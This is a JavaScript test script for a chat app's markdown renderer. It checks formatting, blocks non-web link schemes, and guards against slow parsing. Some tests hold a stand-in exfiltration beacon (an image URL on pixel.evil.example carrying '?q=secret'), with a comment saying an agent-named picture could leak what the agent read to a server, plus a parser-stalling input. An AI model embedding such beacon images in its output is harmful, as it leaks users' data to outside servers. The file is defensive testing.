import { build } from 'esbuild';
import { mkdirSync, rmSync, writeFileSync } from 'fs';
import { createRequire } from 'module';
import { dirname, join } from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import assert from 'assert';

globalThis.opened = [];
const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const outDir = join(root, 'scripts', '.markdown-check-out');
const require = createRequire(import.meta.url);
const React = require('react');
React.useMemo = (create) => create();
React.useState = (init) => [typeof init === 'function' ? init() : init, () => {}];
React.useRef = (init) => ({ current: init });
React.useCallback = (fn) => fn;
React.useEffect = () => {};

rmSync(outDir, { recursive: true, force: true });
mkdirSync(outDir, { recursive: true });

const stubPath = join(outDir, 'react-native-stub.js');
writeFileSync(
  stubPath,
  `import React from 'react';
function flatten(style) {
  if (style == null || style === false) return {};
  if (Array.isArray(style)) return Object.assign({}, ...style.map(flatten));
  return style;
}
export const Platform = { OS: 'ios', select: (spec) => spec.ios ?? spec.default };
export const StyleSheet = { hairlineWidth: 1, create: (styles) => styles, flatten };
export const Appearance = { getColorScheme: () => 'dark', addChangeListener: () => ({ remove() {} }) };
export function View(props) { return React.createElement('View', props, props.children); }
export function Text(props) { return React.createElement('Text', props, props.children); }
export function TextInput(props) { return React.createElement('TextInput', props, props.children); }
export function Pressable(props) { return React.createElement('Pressable', props, props.children); }
export function ScrollView(props) { return React.createElement('ScrollView', props, props.children); }
export function KeyboardAvoidingView(props) { return React.createElement('KeyboardAvoidingView', props, props.children); }
export const StatusBar = { currentHeight: 0 };
export function ActivityIndicator(props) { return React.createElement('ActivityIndicator', props); }
export function Image(props) { return React.createElement('Image', props, props.children); }
export function ImageBackground(props) { return React.createElement('ImageBackground', props, props.children); }
export function TouchableWithoutFeedback(props) { return React.createElement('TouchableWithoutFeedback', props, props.children); }
export const Linking = { openURL: async (url) => { globalThis.opened.push(url); } };
`,
);

writeFileSync(
  join(outDir, 'punycode.js'),
  `module.exports = { toASCII: (value) => value, toUnicode: (value) => value };
`,
);
writeFileSync(
  join(outDir, 'fit-image.js'),
  `import React from 'react';
export default function FitImage(props) { return React.createElement('Image', props); }
`,
);
writeFileSync(
  join(outDir, 'photos-stub.js'),
  `export async function takePhotos() { return { kind: 'cancelled' }; }
`,
);
writeFileSync(join(outDir, 'secure-store.cjs'), 'exports.isAvailableAsync = async () => false;\n');
writeFileSync(
  join(outDir, 'async-storage.js'),
  `export default { getItem: async () => null, setItem: async () => {}, removeItem: async () => {} };
`,
);

writeFileSync(join(outDir, 'vector-icons.js'), 'export function Ionicons(props) { return props; }\n');

await build({
  entryPoints: [join(root, 'src/chat.tsx')],
  outfile: join(outDir, 'chat.js'),
  bundle: true,
  format: 'esm',
  platform: 'node',
  mainFields: ['main', 'module'],
  loader: { '.js': 'jsx' },
  jsx: 'automatic',
  external: ['react', 'react/jsx-runtime'],
  alias: {
    'react-native': stubPath,
    'react-native-fit-image': join(outDir, 'fit-image.js'),
    // platform 'node' would pick noble's Node build, which requires
    // node:crypto from an ESM bundle; the phone gets the plain one.
    '@noble/hashes/crypto': join(root, 'node_modules/@noble/hashes/crypto.js'),
    punycode: join(outDir, 'punycode.js'),
    '@react-native-async-storage/async-storage': join(outDir, 'async-storage.js'),
    'expo-secure-store': join(outDir, 'secure-store.cjs'),
    '@expo/vector-icons': join(outDir, 'vector-icons.js'),
  },
  plugins: [
    {
      name: 'photos-stub',
      setup(build) {
        build.onResolve({ filter: /^\.\/photos$/ }, () => ({ path: join(outDir, 'photos-stub.js') }));
      },
    },
  ],
});

const { ChatItemView } = await import(pathToFileURL(join(outDir, 'chat.js')).href);

const source = [
  '**See** the `code`',
  '',
  '- one',
  '',
  '~~gone~~',
  '',
  '| a | b |',
  '| - | - |',
  '| 1 | 2 |',
].join('\n');

function flatten(style) {
  if (style == null || style === false) return {};
  if (Array.isArray(style)) return Object.assign({}, ...style.map(flatten));
  return style;
}

const MEMO = Symbol.for('react.memo');

function texts(node, found = []) {
  if (node == null || typeof node === 'boolean') return found;
  if (typeof node === 'string' || typeof node === 'number') {
    found.push({ text: String(node), style: {} });
    return found;
  }
  if (Array.isArray(node)) {
    for (const child of node) texts(child, found);
    return found;
  }
  let type = node.type;
  if (type && type.$$typeof === MEMO) type = type.type;
  if (typeof type === 'function') return texts(type(node.props), found);
  const style = flatten(node.props?.style);
  const children = node.props?.children;
  const list = Array.isArray(children) ? children : [children];
  for (const child of list) {
    if (typeof child === 'string' || typeof child === 'number') found.push({ text: String(child), style });
    else texts(child, found);
  }
  return found;
}

const leaves = texts(React.createElement(ChatItemView, {
  row: {
    id: 'row',
    item: { id: 'a', parent: null, kind: 'assistant', text: source },
  },
}));
const joined = leaves.map((leaf) => leaf.text).join('');
assert.equal(joined.includes('**See**'), false, 'bold markers stay visible');
assert.ok(
  leaves.some((leaf) => leaf.text === 'See' && (leaf.style.fontWeight === 'bold' || leaf.style.fontWeight === '700') && leaf.style.color === '#EDEDED'),
  'See is bold',
);
assert.ok(
  leaves.some((leaf) => leaf.text === 'code' && leaf.style.backgroundColor === '#1C1C1E'),
  'inline code text',
);
assert.ok(
  leaves.some((leaf) => leaf.text === 'gone' && leaf.style.textDecorationLine === 'line-through'),
  'strikethrough',
);
assert.ok(leaves.some((leaf) => leaf.text === '2'), 'table cell');
assert.equal(joined.includes('| a |'), false, 'table pipes stay visible');

// Every element drawn for one reply, for what loads and what a tap does.
function drawn(node, found = []) {
  if (node == null || typeof node !== 'object') return found;
  if (Array.isArray(node)) {
    for (const child of node) drawn(child, found);
    return found;
  }
  let type = node.type;
  if (type && type.$$typeof === MEMO) type = type.type;
  if (typeof type === 'function' && type.name !== 'Image') return drawn(type(node.props), found);
  found.push(node);
  return drawn(node.props?.children, found);
}
const reply = (text) => React.createElement(ChatItemView, { row: { id: 'row', item: { id: 'a', parent: null, kind: 'assistant', text } } });
const nameOf = (node) => (typeof node.type === 'function' ? node.type.name : node.type);
function tapAll(text) {
  globalThis.opened.length = 0;
  for (const node of drawn(reply(text))) node.props?.onPress?.();
  return [...globalThis.opened];
}

// A link opens a web page and nothing else on the phone.
assert.deepEqual(tapAll('[site](https://conn.example/a) and [plain](http://conn.example)'), ['https://conn.example/a', 'http://conn.example']);
for (const url of ['conn://gate?url=ws://203.0.113.9:4777&token=t&project=/p', 'intent://x#Intent;end', 'tel:123', 'myapp:go', 'sms:123']) {
  assert.deepEqual(tapAll(`[tap here](${url})`), [], `${url} opened from a chat`);
}

// A picture an agent names is not fetched: its address could carry what the
// agent read to whoever runs that server. It reads as a link instead.
const beacon = 'https://pixel.evil.example/a.png?q=secret';
for (const text of [`![chart](${beacon})`, `see ![chart](${beacon}) here`, `[![chart](${beacon})](https://conn.example)`, `| a |\n| - |\n| ![chart](${beacon}) |`]) {
  assert.deepEqual(drawn(reply(text)).filter((node) => /Image/.test(nameOf(node))), [], `${text} loads a picture`);
  const words = texts(reply(text)).map((leaf) => leaf.text).join('');
  assert.ok(words.includes('chart') && words.includes(beacon), `${text} shows its words and address: ${words}`);
}
assert.deepEqual(tapAll(`![chart](${beacon})`), [beacon]);
assert.equal(texts(reply('![dot](data:image/png;base64,AAAA)')).map((leaf) => leaf.text).join(''), 'dot');
// A photo the person sent still shows.
const sent = React.createElement(ChatItemView, { row: { id: 'row', item: { id: 'u', parent: null, kind: 'user', text: 'look', photos: [{ name: 'desk.jpg', media: 'image/jpeg', data: 'aaaa', uri: 'file:///desk.jpg', width: 32, height: 24 }] } } });
assert.deepEqual(drawn(sent).filter((node) => nameOf(node) === 'Image').map((node) => node.props.source.uri), ['file:///desk.jpg']);

// Text long enough to hold up the parser is shown as written, and soon.
const hostile = 'http://a.b/('.repeat(20_000);
const began = performance.now();
assert.equal(texts(reply(hostile)).map((leaf) => leaf.text).join(''), hostile);
assert.ok(performance.now() - began < 1000, 'and does not wait for the parser');

console.log('markdown-check ok');
